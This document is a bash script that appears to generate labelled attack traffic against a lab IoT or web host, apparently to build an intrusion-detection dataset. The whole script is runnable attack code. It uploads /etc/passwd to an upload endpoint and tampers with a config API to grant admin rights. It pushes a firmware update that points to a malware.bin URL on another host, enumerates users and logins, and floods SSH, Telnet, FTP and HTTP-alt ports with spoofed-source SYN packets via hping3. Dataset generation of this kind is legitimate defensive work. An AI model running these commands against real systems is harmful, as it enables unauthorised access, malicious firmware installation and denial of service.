#!/bin/bash
# Test script for remaining web attacks + spoofing
# 30s each, 1min break between

TARGET="192.168.1.215"
DURATION=30
BREAK=60

log() { echo "[$(date +'%H:%M:%S')] $1 - $2"; }
rest() { echo "  Resting ${BREAK}s..."; sleep $BREAK; }

echo "========================================"
echo "Web + Spoofing Test 2 (${DURATION}s each)"
echo "Start: $(date)"
echo "========================================"

# 1. Web_FileUpload
echo ""; echo "=== [1/9] Web_FileUpload ==="
log "Web_FileUpload" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/upload" \
        -F "file=@/etc/passwd" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/upload" \
        -F "file=@/etc/hostname" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/upload" \
        -H "Content-Type: multipart/form-data" \
        -F "file=@/proc/version" -o /dev/null
    sleep 0.05
done
log "Web_FileUpload" "end"
rest

# 2. Web_ConfigTamper
echo ""; echo "=== [2/9] Web_ConfigTamper ==="
log "Web_ConfigTamper" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/config" \
        -H "Content-Type: application/json" \
        -d '{"admin":"true","debug":"true","secret":"hacked"}' -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/config" \
        -H "Content-Type: application/json" \
        -d '{"password":"newpass","role":"admin"}' -o /dev/null
    sleep 0.05
done
log "Web_ConfigTamper" "end"
rest

# 3. Web_Firmware
echo ""; echo "=== [3/9] Web_Firmware ==="
log "Web_Firmware" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/firmware" \
        -H "Content-Type: application/json" \
        -d '{"version":"evil-1.0","url":"http://192.168.1.150/malware.bin"}' -o /dev/null
    curl -s "http://$TARGET:5000/api/firmware" -o /dev/null
    sleep 0.05
done
log "Web_Firmware" "end"
rest

# 4. Web_UserEnum
echo ""; echo "=== [4/9] Web_UserEnum ==="
log "Web_UserEnum" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/users" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/login" \
        -d "username=admin&password=wrong" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/login" \
        -d "username=root&password=wrong" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?id=1" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?id=2" -o /dev/null
    sleep 0.05
done
log "Web_UserEnum" "end"
rest

# 5. Spoofing_SSH
echo ""; echo "=== [5/9] Spoofing_SSH ==="
log "Spoofing_SSH" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 2244 $TARGET -q
log "Spoofing_SSH" "end"
rest

# 6. Spoofing_Telnet
echo ""; echo "=== [6/9] Spoofing_Telnet ==="
log "Spoofing_Telnet" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 23 $TARGET -q
log "Spoofing_Telnet" "end"
rest

# 7. Spoofing_FTP
echo ""; echo "=== [7/9] Spoofing_FTP ==="
log "Spoofing_FTP" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 21 $TARGET -q
log "Spoofing_FTP" "end"
rest

# 8. Spoofing_HTTP_Alt
echo ""; echo "=== [8/9] Spoofing_HTTP_Alt ==="
log "Spoofing_HTTP_Alt" "start"
timeout $DURATION hping3 --spoof 192.168.1.100 -S -i u1000 -p 8080 $TARGET -q
log "Spoofing_HTTP_Alt" "end"
rest

# 9. Spoofing_SSH_Custom (port 2244 from different fake IP)
echo ""; echo "=== [9/9] Spoofing_SSH_Custom ==="
log "Spoofing_SSH_Custom" "start"
timeout $DURATION hping3 --spoof 192.168.1.101 -S -i u1000 -p 2244 $TARGET -q
log "Spoofing_SSH_Custom" "end"

echo ""
echo "========================================"
echo "Test 2 complete! Check features folder."
echo "End: $(date)"
echo "========================================"
